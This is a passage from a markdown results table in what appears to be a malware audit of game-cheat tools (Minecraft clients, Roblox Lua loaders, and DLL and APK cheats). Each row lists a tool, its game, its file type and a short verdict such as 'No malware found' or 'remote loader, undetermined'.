| 288 | VenusWare | Minecraft | Minecraft client | 1/1 + 8 comp. | No malware found; self-destruct hides its own folders and scrubs the game logs ([#9](#obfuscated-minecraft-clients)) |
| 64 | Wurst | Minecraft | Minecraft client | 28/28 + 9 comp. | No malware found |
| 321 | XIPEX | Palworld | DLL | 1/1 + 1 comp. | No malware found |
| 240 | Asthmaphobia | Phasmophobia | DLL | 1/1 + 2 comp. | No malware found |
| 181 | PhasmoMenu | Phasmophobia | EXE | 1/1 + 1 comp. | No malware found |
| 312 | PhasmophoExt | Phasmophobia | DLL | 1/1 + 1 comp. | No malware found |
| 273 | 99 Nights in the Forest | Roblox | Lua loader | 3/3 + 1 comp. | Remote loader; some fetched scripts obfuscated, undetermined ([#9](#roblox-scripts)) |
| 199 | A Universal Time | Roblox | Lua loader | 4/4 + 1 comp. | Remote loader; some fetched scripts obfuscated, undetermined ([#9](#roblox-scripts)) |
| 200 | Adopt Me | Roblox | Lua loader | 1/1 + 1 comp. | Remote loader; some fetched scripts obfuscated, undetermined ([#9](#roblox-scripts)) |
| 201 | Anime Defenders | Roblox | Lua loader | 4/4 + 1 comp. | Remote loader; some fetched scripts obfuscated, undetermined ([#9](#roblox-scripts)) |
| 202 | Arsenal | Roblox | Lua loader | 3/3 + 1 comp. | Remote loader; some fetched scripts obfuscated, undetermined ([#9](#roblox-scripts)) |
| 203 | Blade Ball | Roblox | Lua loader | 4/4 + 1 comp. | Remote loader; some fetched scripts obfuscated, undetermined ([#9](#roblox-scripts)) |
| 193 | Blox Fruits | Roblox | Lua loader | 4/4 + 1 comp. | Remote loader; some fetched scripts obfuscated, undetermined ([#9](#roblox-scripts)) |
| 194 | Brookhaven RP | Roblox | Lua loader | 3/3 + 1 comp. | Remote loader; some fetched scripts obfuscated, undetermined ([#9](#roblox-scripts)) |
| 195 | Doors | Roblox | Lua loader | 3/3 + 1 comp. | Remote loader; some fetched scripts obfuscated, undetermined ([#9](#roblox-scripts)) |
| 272 | Fish It | Roblox | Lua loader | 2/2 + 1 comp. | Remote loader; some fetched scripts obfuscated, undetermined ([#9](#roblox-scripts)) |
| 208 | Five Nights TD | Roblox | Lua loader | 1/1 + 1 comp. | Remote loader; fetched scripts readable, nothing found ([#9](#roblox-scripts)) |
| 205 | Grand Piece Online | Roblox | Lua loader | 2/2 + 1 comp. | Remote loader; fetched scripts readable, nothing found ([#9](#roblox-scripts)) |
| 276 | Grow a Garden | Roblox | Lua loader | 2/2 + 1 comp. | Remote loader; some fetched scripts obfuscated, undetermined ([#9](#roblox-scripts)) |
| 209 | JailBreak | Roblox | Lua loader | 3/3 + 1 comp. | Remote loader; some fetched scripts obfuscated, undetermined ([#9](#roblox-scripts)) |
| 196 | Meme Sea | Roblox | Lua loader | 2/2 + 1 comp. | Remote loader; some fetched scripts obfuscated, undetermined ([#9](#roblox-scripts)) |
| 197 | Murder Mystery | Roblox | Lua loader | 5/5 + 1 comp. | Remote loader; some fetched scripts obfuscated, undetermined ([#9](#roblox-scripts)) |
| 206 | Pet Simulator 99 | Roblox | Lua loader | 4/4 + 1 comp. | Remote loader; some fetched scripts obfuscated, undetermined ([#9](#roblox-scripts)) |
| 277 | Plants Vs Brainrots | Roblox | Lua loader | 2/2 + 1 comp. | Remote loader; some fetched scripts obfuscated, undetermined ([#9](#roblox-scripts)) |
| 198 | Rivals | Roblox | Lua loader | 3/3 + 1 comp. | Remote loader; some fetched scripts obfuscated, undetermined ([#9](#roblox-scripts)) |
| 210 | Slap Battles | Roblox | Lua loader | 2/2 + 1 comp. | Remote loader; some fetched scripts obfuscated, undetermined ([#9](#roblox-scripts)) |
| 287 | Solara LuaExecutor | Roblox | EXE | 1/1 + 2 comp. | No malware found: executor; runs remote scripts ([#8](#8-code-that-arrives-later)) |
| 274 | Steal a Brainrot | Roblox | Lua loader | 2/2 + 1 comp. | Remote loader; some fetched scripts obfuscated, undetermined ([#9](#roblox-scripts)) |
| 275 | The Forge | Roblox | Lua loader | 2/2 + 1 comp. | Remote loader; some fetched scripts obfuscated, undetermined ([#9](#roblox-scripts)) |
| 207 | The Strongest Battlegrounds | Roblox | Lua loader | 3/3 + 1 comp. | Remote loader; some fetched scripts obfuscated, undetermined ([#9](#roblox-scripts)) |
| 211 | Toilet Tower Defense | Roblox | Lua loader | 1/1 + 1 comp. | Remote loader; the script it fetches returns 404 ([#9](#roblox-scripts)) |
| 286 | Xeno LuaExecutor | Roblox | launch path + component | 1/1 + 3 comp. | No malware found: executor; runs remote scripts ([#8](#8-code-that-arrives-later)) |
| 172 | BaffClient | Rust (legacy) | DLL | 1/1 + 1 comp. | No malware found: original IP logger patched out ([#6](#6-baffclient-had-a-logger-someone-patched-it-out)) |
| 160 | CatHack | Rust (legacy) | DLL | 1/1 + 1 comp. | No malware found |
| 161 | LastDesirePro | Rust (legacy) | DLL | 1/1 | No malware found |
| 218 | Sikira | Rust (legacy) | DLL | 1/1 + 1 comp. | No malware found |
| 132 | Superiority | Rust (legacy) | DLL | 1/1 + 1 comp. | No malware found |
| 223 | StandBox | Standoff 2 | Android APK | 1/1 | No malware indicators; fan-made game ([#9](#android-packages)) |
| 234 | StandChillow | Standoff 2 | Android APK | 1/1 | No malware indicators; fan-made game ([#9](#android-packages)) |
| 235 | StandKnife | Standoff 2 | Android APK | 1/1 | No malware indicators; fan-made game ([#9](#android-packages)) |
| 222 | Standleo | Standoff 2 | Android APK | 1/1 | No malware indicators; fan-made game ([#9](#android-packages)) |
| 306 | Neractive | Steam app 3199170 | DLL | 1/1 + 1 comp. | No malware found |
| 192 | Amalgam/Fusion | TF2 | DLL | 4/4 + 1 comp. | No malware found |
| 324 | Unibox | TF2 | DLL | 2/2 + 1 comp. | No malware found |
| 233 | Toca Boca | Toca Boca | Android APK | 1/1 | No malware indicators; repack ([#9](#android-packages)) |
| 310 | WarframeHelper | Warframe | DLL | 1/1 + 1 comp. | No malware found: script HTTP/DNS API |
